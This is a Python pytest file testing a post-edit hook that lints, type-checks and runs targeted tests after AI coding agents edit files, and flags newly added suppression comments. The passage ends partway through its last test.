# SPDX-License-Identifier: Apache-2.0
"""Tests of the shared post-edit hook script and harness hook configurations."""

import json
import shutil
import stat
import subprocess
import sys
from pathlib import Path
from typing import TYPE_CHECKING

import pytest

from scripts import post_edit_hook as hook
from tests.support import enter, git
from tests.tooling.hooks import (
    POST_EDIT_SCRIPT,
    ROOT,
    check_was_called,
    run_hook_payload,
)

if TYPE_CHECKING:
    from collections.abc import Sequence

    from tests.sandbox import Sandbox

DIAGNOSTIC = "error: .agents/wio/rules/docs/DOC001.md: bad rule"
NEEDS_GIT = pytest.mark.skipif(shutil.which("git") is None, reason="needs git")
LAUNCHER = ROOT / "scripts" / "post-edit-hook.sh"


class _FakeRunner:
    """In-memory `Runner` fake recording invoked commands and toggling failures."""

    def __init__(
        self,
        *,
        failing: frozenset[str] = frozenset(),
        git_diff: str = "",
        git_untracked: str = "",
        git_file_diff: str = "",
        in_git: bool = False,
        tracked: bool = False,
        real_git: bool = False,
    ) -> None:
        """Configure tool failure toggles and optional git responses.

        Args:
            failing: Tool keys (`ruff`, `complexipy`, `pyrefly`, `pytest`, `rumdl`,
                `wio`) that return exit code 1 with sample diagnostics.
            git_diff: Output for `git diff --name-only`.
            git_untracked: Output for `git ls-files --others --exclude-standard`.
            git_file_diff: Output for `git diff -U0 HEAD -- <file>`.
            in_git: Whether `git rev-parse` succeeds.
            tracked: Whether `git ls-files --error-unmatch` succeeds.
            real_git: Delegate `git` commands to the real subprocess runner.
        """
        self.calls: list[list[str]] = []
        self._failing = failing
        self._git_diff = git_diff
        self._git_untracked = git_untracked
        self._git_file_diff = git_file_diff
        self._in_git = in_git
        self._tracked = tracked
        self._real_git = real_git

    def _git_result(self, args: Sequence[str]) -> hook.CommandResult:
        """Return configured git responses for `args`.

        Args:
            args: Full `git ...` command line.

        Returns:
            Simulated `CommandResult` for the git subcommand.
        """
        match tuple(args[1:3]):
            case ("rev-parse", "--is-inside-work-tree") | ("rev-parse", "--verify"):
                return hook.CommandResult(0 if self._in_git else 1, "true\n", "")
            case ("ls-files", "--error-unmatch"):
                return hook.CommandResult(0 if self._tracked else 1, "", "")
            case ("ls-files", "--others"):
                return hook.CommandResult(0, self._git_untracked, "")
            case ("diff", "--name-only"):
                return hook.CommandResult(0, self._git_diff, "")
            case ("diff", "-U0"):
                return hook.CommandResult(0, self._git_file_diff, "")
            case _:
                return hook.CommandResult(0, "", "")

    def _uv_result(self, args: Sequence[str]) -> hook.CommandResult:
        """Return simulated `uv run ...` lint/test results.

        Args:
            args: Full `uv run ...` command line.

        Returns:
            Simulated `CommandResult`.
        """
        cmd = " ".join(args)
        samples = (
            (
                "ruff",
                "uv run ruff check --force-exclude --fix --quiet",
                "",
            ),
            (
                "ruff",
                "uv run ruff check --force-exclude --output-format concise",
                "bad.py:1:1: E501 Line too long\n",
            ),
            ("complexipy", "uv run complexipy -f --plain --color no", "bad.py fn 9\n"),
            (
                "pyrefly",
                "uv run pyrefly check",
                "ERROR bad.py:1:1: type mismatch [bad-return]\n",
            ),
            (
                "pytest",
                "uv run pytest -q --no-header --tb=line",
                "FAILED tests/unit/test_mod.py::test_x\n",
            ),
            (
                "rumdl",
                "uv run rumdl check --fix --output-format concise",
                "doc.md:3:1: [MD001] Heading\n",
            ),
            ("wio", "uv run wio ", f"{DIAGNOSTIC}\n"),
        )
        for key, prefix, output in samples:
            if key in self._failing and cmd.startswith(prefix):
                return hook.CommandResult(1, output, "")
        return hook.CommandResult(0, "", "")

    def __call__(self, args: Sequence[str], cwd: Path) -> hook.CommandResult:
        """Record `args` and dispatch to git or uv simulation.

        Args:
            args: Command and arguments.
            cwd: Working directory (unused in fake).

        Returns:
            Simulated `CommandResult`.
        """
        self.calls.append(list(args))
        if args and args[0] == "git":
            if self._real_git:
                return hook.run_subprocess(args, cwd)
            return self._git_result(args)
        if args and args[0] == "uv":
            return self._uv_result(args)
        return hook.CommandResult(0, "", "")


def _antigravity_command() -> str:
    """Read the `PostToolUse` hook command from `.agents/hooks.json`.

    Returns:
        The shell command configured for Antigravity post-edit hooks.
    """
    data = json.loads((ROOT / ".agents" / "hooks.json").read_text())
    entries = data["wio-post-edit"]["PostToolUse"]
    assert len(entries) == 1
    hooks = entries[0]["hooks"]
    assert len(hooks) == 1
    return str(hooks[0]["command"])


def _codex_command() -> str:
    """Read the `PostToolUse` hook command from `.codex/hooks.json`.

    Returns:
        The shell command configured for Codex CLI post-edit hooks.
    """
    data = json.loads((ROOT / ".codex" / "hooks.json").read_text())
    entries = data["hooks"]["PostToolUse"]
    assert len(entries) == 1
    hooks = entries[0]["hooks"]
    assert len(hooks) == 1
    return str(hooks[0]["command"])


def test_post_edit_script_and_launcher_are_executable_with_shebangs() -> None:
    """Both the Python hook and its POSIX launcher are executable with shebangs."""
    # Given the Python post-edit script and its `.venv`-preferring shell launcher
    launcher = ROOT / "scripts" / "post-edit-hook.sh"

    # When their permissions and first lines are read
    py_exec = bool(POST_EDIT_SCRIPT.stat().st_mode & stat.S_IXUSR)
    sh_exec = bool(launcher.stat().st_mode & stat.S_IXUSR)
    py_shebang = POST_EDIT_SCRIPT.read_text().splitlines()[0]
    sh_shebang = launcher.read_text().splitlines()[0]

    # Then both are executable with the expected shebangs
    assert py_exec
    assert sh_exec
    assert py_shebang == "#!/usr/bin/env python3"
    assert sh_shebang == "#!/bin/sh"


def test_antigravity_hooks_config_wires_edit_and_shell_tools_to_shared_script() -> None:
    """`.agents/hooks.json` wires Antigravity edit and shell tools to the script."""
    # Given `.agents/hooks.json`
    data = json.loads((ROOT / ".agents" / "hooks.json").read_text())

    # When its `wio-post-edit` `PostToolUse` entry is read
    [entry] = data["wio-post-edit"]["PostToolUse"]
    matcher_tools = set(entry["matcher"].split("|"))
    command = _antigravity_command()

    # Then it matches Antigravity edit and shell tools and invokes the script
    assert {
        "edit_file",
        "write_file",
        "replace_file_content",
        "multi_replace_file_content",
        "write_to_file",
        "run_command",
    } <= matcher_tools
    assert command == "../scripts/post-edit-hook.sh antigravity"


def test_codex_hooks_config_wires_patch_edit_and_bash_to_shared_script() -> None:
    """`.codex/hooks.json` matches Codex edit and shell tools and calls the script."""
    # Given `.codex/hooks.json`
    data = json.loads((ROOT / ".codex" / "hooks.json").read_text())

    # When its `PostToolUse` entry is read
    [entry] = data["hooks"]["PostToolUse"]
    matcher_tools = set(entry["matcher"].split("|"))
    command = _codex_command()

    # Then it matches `apply_patch`, edit aliases, and `Bash` and invokes the script
    assert {"apply_patch", "Edit", "Write", "Bash"} <= matcher_tools
    assert command == "./scripts/post-edit-hook.sh codex"


def test_python_edit_runs_per_file_checks_and_targeted_pytest(
    sandbox: Sandbox,
) -> None:
    """Editing a repo module runs ruff, complexipy, pyrefly, and matching unit tests."""
    # Given a repo with a module and matching unit test whose checks fail
    mod = sandbox.root / "src" / "wio" / "demo" / "mod.py"
    unit = sandbox.root / "tests" / "unit" / "demo" / "test_mod.py"
    mod.parent.mkdir(parents=True)
    unit.parent.mkdir(parents=True)
    mod.write_text("x = 1\n")
    unit.write_text("def test_ok() -> None:\n    assert True\n")
    (sandbox.root / "pyproject.toml").write_text("[project]\nname = 'demo'\n")
    runner = _FakeRunner(failing=frozenset({"ruff", "complexipy", "pyrefly", "pytest"}))

    # When the hook checks an edit of the module in Claude mode
    code, out, err = hook.process_payload(
        "claude", {"tool_input": {"file_path": str(mod)}}, sandbox.root, runner
    )

    # Then it exits 2, reports all four diagnostics, and targeted the matching unit test
    assert code == 2
    assert out == ""
    assert "[ruff]" in err
    assert "[complexipy]" in err
    assert "[pyrefly]" in err
    assert "[pytest]" in err
    assert any(
        c[:5] == ["uv", "run", "pytest", "-q", "--no-header"] and str(unit) in c
        for c in runner.calls
    )


@pytest.mark.parametrize(
    ("edited_rel", "expected_test_rel"),
    [
        ("tests/unit/test_demo.py", "tests/unit/test_demo.py"),
        ("scripts/demo_tool.py", "tests/tooling/test_demo_tool.py"),
    ],
    ids=["unit-test-file", "script-module-to-tooling-test"],
)
def test_editing_python_file_runs_matching_targeted_pytest(
    sandbox: Sandbox, edited_rel: str, expected_test_rel: str
) -> None:
    """Editing a test file or `scripts/` module targets its matching test file."""
    # Given the edited file and its matching test file with a failing `pytest`
    edited = sandbox.root / edited_rel
    target_test = sandbox.root / expected_test_rel
    edited.parent.mkdir(parents=True, exist_ok=True)
    target_test.parent.mkdir(parents=True, exist_ok=True)
    edited.write_text("x = 1\n")
    target_test.write_text("def test_demo() -> None:\n    assert False\n")
    runner = _FakeRunner(failing=frozenset({"pytest"}))

    # When the hook checks an edit of that file
    code, out, err = hook.process_payload(
        "claude", {"tool_input": {"file_path": str(edited)}}, sandbox.root, runner
    )

    # Then it exits 2 with `[pytest]` diagnostics targeting the expected test file
    assert code == 2
    assert out == ""
    assert "[pytest]" in err
    assert any(
        c[:3] == ["uv", "run", "pytest"] and str(target_test) in c for c in runner.calls
    )


def test_markdown_edit_reports_remaining_rumdl_diagnostics(sandbox: Sandbox) -> None:
    """Editing a Markdown file inside the repo surfaces unfixable `rumdl` errors."""
    # Given a Markdown file inside the repository and a failing `rumdl` check
    doc = sandbox.root / "notes.md"
    doc.write_text("# Title\n\n### Skipped\n")
    runner = _FakeRunner(failing=frozenset({"rumdl"}))

    # When the hook checks the edited Markdown file in Antigravity mode
    code, out, err = hook.process_payload(
        "antigravity", {"toolCall": {"args": {"Path": str(doc)}}}, sandbox.root, runner
    )
    result = json.loads(out)

    # Then Antigravity exits 0 with the `rumdl` diagnostic in `overwriteResult`
    assert (code, err) == (0, "")
    assert "[rumdl]" in result["overwriteResult"]
    assert "MD001" in result["overwriteResult"]


def test_file_outside_repo_skips_per_file_checks(
    sandbox: Sandbox, tmp_path: Path
) -> None:
    """Files outside the repository root are not formatted or checked."""
    # Given a Python file outside the repository directory
    outside = tmp_path / "outside"
    outside.mkdir()
    external = outside / "scratch.py"
    external.write_text("x = 1  # noqa: F401\n")
    runner = _FakeRunner(failing=frozenset({"ruff"}))

    # When the hook receives an edit for that external file
    code, out, err = hook.process_payload(
        "claude", {"tool_input": {"file_path": str(external)}}, sandbox.root, runner
    )

    # Then it exits silently without invoking any linter or suppression check
    assert (code, out, err, runner.calls) == (0, "", "", [])


@pytest.mark.parametrize(
    "line",
    [
        "x = 1  # noqa: F401\n",
        "x = 1  # type: ignore[assignment]\n",
        "x = 1  # pyrefly: ignore [bad-return]\n",
    ],
    ids=["noqa", "type-ignore", "pyrefly-ignore"],
)
def test_new_suppression_comment_is_reported(sandbox: Sandbox, line: str) -> None:
    """New `# noqa`, `# type: ignore`, and `# pyrefly: ignore` comments are flagged."""
    # Given a new Python file inside the repo with a suppression comment
    target = sandbox.root / "sample.py"
    target.write_text(line)
    runner = _FakeRunner()

    # When the hook checks the edited file
    code, out, err = hook.process_payload(
        "claude", {"tool_input": {"file_path": str(target)}}, sandbox.root, runner
    )

    # Then it reports the new suppression citing `python.PYT005`
    assert code == 2
    assert out == ""
    assert "[suppression]" in err
    assert "python.PYT005" in err


def test_preexisting_suppression_and_multiline_strings_are_not_flagged(
    sandbox: Sandbox,
) -> None:
    """Committed suppressions and string literals do not trigger warnings."""
    # Given a tracked file with a committed suppression on line 1 and added lines 2-5
    target = sandbox.root / "tracked.py"
    target.write_text(
        "a = 1  # noqa: F401\n"
        'msg = "ignore # noqa: F401 in string"\n'
        'doc = """\n'
        "    # type: ignore[misc]\n"
        '"""\n'
    )
    runner = _FakeRunner(
        in_git=True,
        tracked=True,
        git_file_diff="@@ -1,0 +2,4 @@\n+msg = ...\n",
    )

    # When the hook checks that tracked file
    code, out, err = hook.process_payload(
        "claude", {"tool_input": {"file_path": str(target)}}, sandbox.root, runner
    )

    # Then neither the committed suppression nor quoted strings are flagged
    assert (code, out, err) == (0, "", "")


@pytest.mark.parametrize(
    "command",
    [
        "sed -i '' 's/x = 1/x = 1/' edited.py",
        "gsed -i 's/x = 1/x = 1/' edited.py",
        "awk -i inplace '{print}' edited.py",
        "gawk -i inplace '{print}' edited.py",
        "perl -pi -e 's/x = 1/x = 1/' edited.py",
        "sd 'x = 1' 'x = 1' edited.py",
        'python -c \'from pathlib import Path; Path("edited.py").write_text("x")\'',
        "python3 -c \"open('edited.py', 'w').write('x')\"",
        (
            "uv run --no-sync python -c "
            '\'from pathlib import Path; Path("edited.py").write_text("x")\''
        ),
        (
            "python3 - <<'EOF'\n"
            'from pathlib import Path\nPath("edited.py").write_text("x")\nEOF'
        ),
        "echo 'x = 1' | tee edited.py",
        "cat <<'EOF' > edited.py\nx = 1\nEOF",
        "sed 's/a/b/' edited.py > tmp.py && mv tmp.py edited.py",
        "cp other.py edited.py",
    ],
    ids=[
        "sed-inplace-bsd",
        "gsed-inplace",
        "awk-inplace",
        "gawk-inplace",
        "perl-inplace",
        "sd-inplace",
        "python-c-write-text",
        "python3-c-open-write",
        "uv-run-python-c",
        "python3-heredoc",
        "tee",
        "heredoc-redirect",
        "redirect-and-mv",
        "cp",
    ],
)
def test_shell_edit_commands_run_checks_and_suppression_guard(
    sandbox: Sandbox, command: str
) -> None:
    """Shell file-editing commands trigger per-file checks and suppression guard."""
    # Given a repo file modified by a shell editing command adding a suppression
    (sandbox.root / "edited.py").write_text("x = 1  # noqa: F401\n")
    runner = _FakeRunner(failing=frozenset({"ruff"}))

    # When the hook checks that shell command in Claude mode
    code, out, err = hook.process_payload(
        "claude", {"tool_input": {"command": command}}, sandbox.root, runner
    )

    # Then both the suppression guard and per-file lint diagnostics are reported
    assert code == 2
    assert out == ""
    assert "[suppression]" in err
    assert "[ruff]" in err
    assert any(c[:3] == ["uv", "run", "ruff"] for c in runner.calls)


def test_python_c_dynamic_path_falls_back_to_git_modified_files(
    sandbox: Sandbox,
) -> None:
    """A `python -c` edit with a constructed path still checks git-changed files."""
    # Given a git repo where `python3 -c` wrote `sub/edited.py` via joined parts
    target = sandbox.root / "sub" / "edited.py"
    target.parent.mkdir(parents=True)
    target.write_text("x = 1  # noqa: F401\n")
    cmd = (
        "python3 -c 'from pathlib import Path; "
        '(Path("sub") / "edited.py").write_text("x = 1\\n")\''
    )
    runner = _FakeRunner(
        failing=frozenset({"ruff"}),
        in_git=True,
        git_untracked="sub/edited.py\n",
    )

    # When the hook checks that shell command in Antigravity mode
    code, out, err = hook.process_payload(
        "antigravity",
        {"toolCall": {"args": {"CommandLine": cmd}}},
        sandbox.root,
        runner,
    )
    report = json.loads(out)["overwriteResult"]

    # Then the git fallback discovers `sub/edited.py` and reports diagnostics
    assert (code, err) == (0, "")
    assert "[suppression]" in report
    assert "[ruff]" in report
    assert any(
        c[:3] == ["uv", "run", "ruff"] and "sub/edited.py" in c[-1]
        for c in runner.calls
    )


@pytest.mark.parametrize(
    "command",
    [
        "git status",
        "sed -n '1,5p' sample.py",
        "gsed 's/a/b/' sample.py",
        "awk '{print $1}' sample.py",
        "gawk -F: '{print $1}' sample.py",
        "perl -e 'print 1'",
        "sd --preview 'a' 'b' sample.py",
        "python3 -c 'print(1 + 1)'",
        "python3 -c 'from pathlib import Path; print(Path(\"sample.py\").read_text())'",
        "pytest -q sample.py 2>&1",
        "uv run ruff check sample.py >/dev/null 2>&1",
        'git commit -m "chore: catch sed -i and python -c write_text > foo"',
        'rg "a -> b" sample.py',
    ],
    ids=[
        "git-status",
        "read-only-sed",
        "read-only-gsed",
        "read-only-awk",
        "read-only-gawk",
        "read-only-perl",
        "sd-preview",
        "python3-c-print",
        "python3-c-read-text",
        "fd-redirect-2-to-1",
        "dev-null-redirect",
        "sed-and-python-in-commit-message",
        "quoted-arrow-in-rg",
    ],
)
def test_non_edit_shell_commands_exit_silently_without_invoking_tools(
    sandbox: Sandbox, command: str
) -> None:
    """Non-edit shell commands short-circuit without invoking any tool."""
    # Given a repo with a Python file and a non-edit shell command payload
    (sandbox.root / "sample.py").write_text("x = 1  # noqa: F401\n")
    runner = _FakeRunner(failing=frozenset({"ruff"}))

    # When the hook checks that non-edit command in Antigravity mode
    code, out, err = hook.process_payload(
        "antigravity",
        {"toolCall": {"args": {"CommandLine": command}}},
        sandbox.root,
        runner,
    )
    parsed = json.loads(out)

    # Then it returns `{}` with empty stderr and invokes no tools
    assert (code, parsed, err, runner.calls) == (0, {}, "", [])


@pytest.mark.slow
@pytest.mark.parametrize(
    "payload",
    [
        {"toolCall": {"args": {"Path": "/work/.agents/wio/rules/docs/DOC001.md"}}},
        {
            "toolCall": {
                "args": {"TargetFile": "/work/.agents/wio/rules/docs/ruleset.toml"}
            }
        },
    ],
    ids=["CLI Path for rule markdown", "IDE TargetFile for ruleset manifest"],
)
def test_antigravity_hook_reports_check_failure_via_overwrite_result(
    tmp_path: Path, payload: dict[str, object]
) -> None:
    """Antigravity mode exits 0 with `overwriteResult` JSON when a check fails."""
    # Given the Antigravity hook command and a failing `wio check rules`
    command = _antigravity_command()
    work_agents = tmp_path / "repo" / ".agents"
    work_agents.mkdir(parents=True)

    # When the hook runs from `.agents/` with an edit of a rule file
    code, out, err = run_hook_payload(
        command,
        tmp_path,
        payload,
        check="check rules",
        exit_code=1,
        output=DIAGNOSTIC,
        cwd=work_agents,
    )
    result = json.loads(out)

    # Then it exits 0 with `overwriteResult` carrying the diagnostic and empty stderr
    assert code == 0
    assert err == ""
    assert check_was_called(tmp_path)
    assert DIAGNOSTIC in result["overwriteResult"]


@pytest.mark.slow
@pytest.mark.parametrize(
    ("payload", "check_exit", "expect_called"),
    [
        (
            {
                "error": "target not found",
                "toolCall": {
                    "args": {"Path": "/work/.agents/wio/rules/docs/DOC001.md"}
                },
            },
            1,
            False,
        ),
        (
            {"toolCall": {"args": {"Path": "/work/src/wio/cli/dispatch.py"}}},
            1,
            False,
        ),
        (
            {"toolCall": {"args": {"Path": "/work/.agents/wio/rules/docs/DOC001.md"}}},
            0,
            True,
        ),
        (
            {"toolCall": {"args": {"Path": "/work/.agents/wio/rules/docs/DOC001.md"}}},
            2,
            True,
        ),
    ],
    ids=[
        "tool call errored",
        "unrelated file",
        "clean rules check",
        "check refused with exit 2",
    ],
)
def test_antigravity_hook_returns_empty_json_when_nothing_to_report(
    tmp_path: Path,
    payload: dict[str, object],
    check_exit: int,
    *,
    expect_called: bool,
) -> None:
    """Antigravity mode exits 0 with `{}` on pass, error skip, or non-1 check exit."""
    # Given the Antigravity hook command and a payload that should not report errors
    command = _antigravity_command()
    work_agents = tmp_path / "repo" / ".agents"
    work_agents.mkdir(parents=True)

    # When the hook runs from `.agents/`
    code, out, err = run_hook_payload(
        command,
        tmp_path,
        payload,
        check="check rules",
        exit_code=check_exit,
        output=DIAGNOSTIC,
        cwd=work_agents,
    )
    parsed = json.loads(out)

    # Then it exits 0 with `{}` and empty stderr
    assert (code, parsed, err) == (0, {}, "")
    assert check_was_called(tmp_path) is expect_called


@pytest.mark.slow
@pytest.mark.parametrize(
    "payload",
    [
        {
            "tool_input": {
                "operations": [
                    {"type": "update", "path": ".agents/wio/rules/docs/DOC001.md"}
                ]
            }
        },
        {"tool_response": {"files_modified": [".agents/wio/rules/docs/ruleset.toml"]}},
        {
            "tool_input": {
                "patch": (
                    "*** Begin Patch\n"
                    "*** Update File: .agents/wio/rules/docs/DOC001.md\n"
                    "@@\n"
                    "*** End Patch\n"
                )
            }
        },
    ],
    ids=["operations array", "files_modified array", "raw apply_patch text"],
)
def test_codex_hook_extracts_relative_paths_and_exits_2_on_failure(
    tmp_path: Path, payload: dict[str, object]
) -> None:
    """Codex mode extracts paths from `apply_patch` payloads and exits 2 on error."""
    # Given the Codex hook command and a failing `wio check rules`
    command = _codex_command()

    # When the hook runs with a Codex `apply_patch` payload
    code, out, err = run_hook_payload(
        command,
        tmp_path,
        payload,
        check="check rules",
        exit_code=1,
        output=DIAGNOSTIC,
    )

    # Then it calls `wio check rules`, prints the diagnostic to stderr, and exits 2
    assert check_was_called(tmp_path)
    assert (code, out, err) == (2, "", f"{DIAGNOSTIC}\n")


@pytest.mark.slow
def test_post_edit_script_defaults_uv_to_offline_no_sync(
    sandbox: Sandbox, tmp_path: Path
) -> None:
    """The script exports `UV_NO_SYNC=1` and `UV_OFFLINE=1` before calling `uv`."""
    # Given a fake `uv` in a sandboxed environment without `UV_NO_SYNC`/`UV_OFFLINE`
    recorded = tmp_path / "env.txt"
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    uv = bin_dir / "uv"
    uv.write_text(
        "#!/bin/sh\n"
        f'printf "%s %s\\n" "$UV_NO_SYNC" "$UV_OFFLINE" > "{recorded}"\n'
        "exit 0\n"
    )
    uv.chmod(uv.stat().st_mode | stat.S_IXUSR)
    python_dir = Path(sys.executable).parent
    env = {
        key: value
        for key, value in sandbox.env.items()
        if key not in {"UV_NO_SYNC", "UV_OFFLINE"}
    }
    env["PATH"] = f"{bin_dir}:{python_dir}:/usr/bin:/bin"
    payload = json.dumps({"tool_input": {"file_path": "/work/.agents/wio/config.toml"}})

    # When the hook script runs on a config edit payload
    done = subprocess.run(
        [str(POST_EDIT_SCRIPT), "claude"],
        input=payload,
        capture_output=True,
        text=True,
        check=False,
        env=env,
        cwd=sandbox.root,
    )
    recorded_flags = recorded.read_text().strip()

    # Then it exits 0 and invokes `uv` with both offline/no-sync defaults enabled
    assert done.returncode == 0
    assert recorded_flags == "1 1"


@NEEDS_GIT
@pytest.mark.slow
def test_real_git_suppression_guard_checks_only_added_lines(
    sandbox: Sandbox, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Against real `git`, suppression detection ignores committed lines."""
    # Given a git repository in the sandbox with a committed suppression on line 1
    git(sandbox, "init", "-q", check=True)
    target = sandbox.root / "tracked.py"
    target.write_text("a = 1  # noqa: F401\n")
    git(sandbox, "add", "tracked.py", check=True)
    git(sandbox, "commit", "-qm", "init", check=True)
    enter(sandbox, monkeypatch)
    runner = _FakeRunner(real_git=True)
    payload: dict[str, object] = {"tool_input": {"file_path": str(target)}}

    # When a multiline docstring with `# type: ignore` is added, and then a real
    # `# pyrefly: ignore` comment is appended, and the hook checks each edit
    target.write_text('a = 1  # noqa: F401\ndoc = """\n    # type: ignore[misc]\n"""\n')
    clean_result = hook.process_payload("claude", payload, sandbox.root, runner)
    target.write_text(
        'a = 1  # noqa: F401\ndoc = """\n    # type: ignore[misc]\n"""\n'
        "b = 2  # pyrefly: ignore [bad-return]\n"
    )
    flagged_code, flagged_out, flagged_err = hook.process_payload(
        "claude", payload, sandbox.root, runner
    )

    # Then only the newly added real suppression comment fails the hook
    assert clean_result == (0, "", "")
    assert (flagged_code, flagged_out) == (2, "")
    assert "b = 2  # pyrefly: ignore [bad-return]" in flagged_err
    assert "a = 1  # noqa: F401" not in flagged_err


@NEEDS_GIT
@pytest.mark.slow
def test_real_git_shell_edit_fallback_discovers_modified_and_untracked_files(
    sandbox: Sandbox, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Against real `git`, dynamic shell edits fall back to modified and new files."""
    # Given a sandboxed git repo with a modified tracked file and an untracked file
    git(sandbox, "init", "-q", check=True)
    tracked = sandbox.root / "mod.py"
    tracked.write_text("x = 1\n")
    git(sandbox, "add", "mod.py", check=True)
    git(sandbox, "commit", "-qm", "init", check=True)
    tracked.write_text("x = 2\n")
    created = sandbox.root / "sub" / "new.py"
    created.parent.mkdir()
    created.write_text("y = 3\n")
    enter(sandbox, monkeypatch)
    runner = _FakeRunner(failing=frozenset({"ruff"}), real_git=True)
    cmd = (
        "python3 -c 'from pathlib import Path; "
        '(Path("sub") / "new.py").write_text("y = 3\\n")\''
    )

    # When the hook checks the dynamic shell edit against real `git`
    code, out, err = hook.process_payload(
        "claude", {"tool_input": {"command": cmd}}, sandbox.root, runner
    )
    checked_files = {
        c[-1]
        for c in runner.calls
        if c[:4] == ["uv", "run", "ruff", "check"] and "--output-format" in c
    }

    # Then both the modified tracked file and untracked file are checked
    assert (code, out) == (2, "")
    assert "[ruff]" in err
    assert checked_files == {str(tracked), str(created)}


@pytest.mark.slow
def test_launcher_runs_under_minimal_path_in_sandbox(sandbox: Sandbox) -> None:
    """The POSIX launcher prefers `.venv/bin/python` even under `PATH=/usr/bin:/bin`."""
    # Given a sandboxed repo with a file containing a suppression and a minimal PATH
    target = sandbox.root / "edited.py"
    target.write_text("x = 1  # noqa: F401\n")
    env = {**sandbox.env, "PATH": "/usr/bin:/bin"}
    cmd = 'python3 -c \'from pathlib import Path; Path("edited.py").write_text("x")\''
    payload = json.dumps(
        {"cwd": str(sandbox.root), "toolCall": {"args": {"CommandLine": cmd}}}
    )

    # When the launcher executes in Antigravity mode under minimal PATH
    done = subprocess.run(
        [str(LAUNCHER), "antigravity"],
        input=payload,
        capture_output=True,
        text=True,
        check=False,
        env=env,
        cwd=ROOT / ".agents",
    )
    report = json.loads(done.stdout)["overwriteResult"]

    # Then it exits 0 with valid JSON reporting the suppression comment
    assert (done.returncode, done.stderr) == (0, "")
    assert "[suppression]" in report
    assert "python.PYT005" in report


def test_launcher_passes_dash_s_to_python() -> None:
    """The POSIX launcher passes `-S` to avoid site-packages startup overhead."""
    # Given the shell launcher script
    text = LAUNCHER.read_text()

    # When its Python invocations are inspected
    exec_lines = [
        line.strip() for line in text.splitlines() if line.lstrip().startswith("exec ")
    ]

    # Then every Python exec passes `-S`
    assert len(exec_lines) == 2
    assert all(" -S " in line for line in exec_lines)


def test_resolve_file_repo_root_stops_at_repo_root(tmp_path: Path) -> None:
    """Worktree walk stops at `repo_root` and never escapes to outer `.git` dirs."""
    # Given an outer directory containing `.git`, a nested `repo_root` without `.git`,
    # and an edited file inside `repo_root` as well as a worktree inside `repo_root`
    outer = tmp_path / "outer"
    (outer / ".git").mkdir(parents=True)
    repo_root = outer / "project"
    plain_file = repo_root / "src" / "mod.py"
    plain_file.parent.mkdir(parents=True)
    plain_file.write_text("x = 1\n")
    worktree = repo_root / ".claude" / "worktrees" / "wt1"
    wt_file = worktree / "src" / "mod.py"
    wt_file.parent.mkdir(parents=True)
    (worktree / ".git").write_text("gitdir: /tmp/wt1\n")
    wt_file.write_text("x = 1\n")

    # When resolving worktree roots for both files and for an external path
    outside_file = tmp_path / "other" / "x.py"
    plain_resolved = hook.resolve_file_repo_root(plain_file, repo_root)
    wt_resolved = hook.resolve_file_repo_root(wt_file, repo_root)
    outside_resolved = hook.resolve_file_repo_root(outside_file, repo_root)

    # Then plain and external paths stay at `repo_root`, while the worktree resolves
    assert plain_resolved == repo_root
    assert wt_resolved == worktree.resolve()
    assert outside_resolved == repo_root


def test_worktree_edit_uses_worktree_root_for_checks_tests_and_wio(
    sandbox: Sandbox,
) -> None:
    """Edits inside `.claude/worktrees/<name>` run checks against that worktree."""
    # Given a main repo root and a nested git worktree with module, unit test,
    # pyproject.toml, and wio config
    worktree = sandbox.root / ".claude" / "worktrees" / "feat"
    mod = worktree / "src" / "wio" / "demo" / "mod.py"
    unit = worktree / "tests" / "unit" / "demo" / "test_mod.py"
    cfg = worktree / ".agents" / "wio" / "config.toml"
    mod.parent.mkdir(parents=True)
    unit.parent.mkdir(parents=True)
    cfg.parent.mkdir(parents=True)
    (worktree / ".git").write_text("gitdir: /tmp/feat\n")
    (worktree / "pyproject.toml").write_text("[project]\nname = 'demo'\n")
    mod.write_text("x = 1  # noqa: F401\n")
    unit.write_text("def test_ok() -> None:\n    assert True\n")
    cfg.write_text("[works]\n")
    inner = _FakeRunner(failing=frozenset({"pytest", "wio"}), in_git=True, tracked=True)
    recorded_cwds: list[Path] = []

    def runner(args: Sequence[str], cwd: Path) -> hook.CommandResult:
        recorded_cwds.append(cwd)
        return inner(args, cwd)

    # When checking both the worktree Python file and worktree wio config from main root
    code, _, err = hook.process_payload(
        "claude",
        {"tool_input": {"operations": [{"path": str(mod)}, {"path": str(cfg)}]}},
        sandbox.root,
        runner,
    )

    # Then committed suppression is not flagged, pytest targets worktree unit test,
    # pyrefly uses worktree pyproject, and all commands run with cwd == worktree
    resolved_wt = worktree.resolve()
    assert code == 2
    assert "[suppression]" not in err
    assert "[pytest]" in err
    assert DIAGNOSTIC in err
    assert recorded_cwds
    assert all(cwd == resolved_wt for cwd in recorded_cwds)
    assert any(
        args[:3] == ["uv", "run", "pytest"] and str(unit) in args
        for args in inner.calls
    )
    assert any(
        args[:3] == ["uv", "run", "pyrefly"]
        and str(worktree / "pyproject.toml") in args
        for args in inner.calls
    )


def test_clean_ruff_fix_skips_second_ruff_check_and_reports_reformat(
    sandbox: Sandbox,
) -> None:
    """Clean `ruff --fix` skips the second check, and disk edits emit `[formatted]`."""
    # Given a repo `.py` file and `.md` file that auto-formatters rewrite on disk
    py_file = sandbox.root / "mod.py"
    md_file = sandbox.root / "doc.md"
    py_file.write_text("x=1\n")
    md_file.write_text("# Title  \n")
    calls: list[list[str]] = []

    def runner(args: Sequence[str], _cwd: Path) -> hook.CommandResult:
        calls.append(list(args))
        if args[:4] == ["uv", "run", "ruff", "format"]:
            py_file.write_text("x = 1\n")
        if args[:4] == ["uv", "run", "rumdl", "check"]:
            md_file.write_text("# Title\n")
        return hook.CommandResult(0, "", "")

    # When both files are processed
    code, _, err = hook.process_payload(
        "claude",
        {
            "tool_input": {
                "operations": [{"path": str(py_file)}, {"path": str(md_file)}]
            }
        },
        sandbox.root,
        runner,
    )

    # Then second ruff check is skipped, rumdl runs once, and `[formatted]` is emitted
    assert code == 2
    assert f"[formatted] {py_file} was reformatted" in err
    assert f"[formatted] {md_file} was reformatted" in err
    assert not any(
        c[:4] == ["uv", "run", "ruff", "check"] and "--output-format" in c
        for c in calls
    )
    assert sum(1 for c in calls if c[:3] == ["uv", "run", "rumdl"]) == 1


def test_prefers_venv_binaries_over_uv_run(sandbox: Sandbox) -> None:
    """Direct `.venv/bin/<tool>` binaries are preferred over `uv run`."""
    # Given a repo with executable `.venv/bin/{ruff,complexipy,pyrefly,rumdl}`
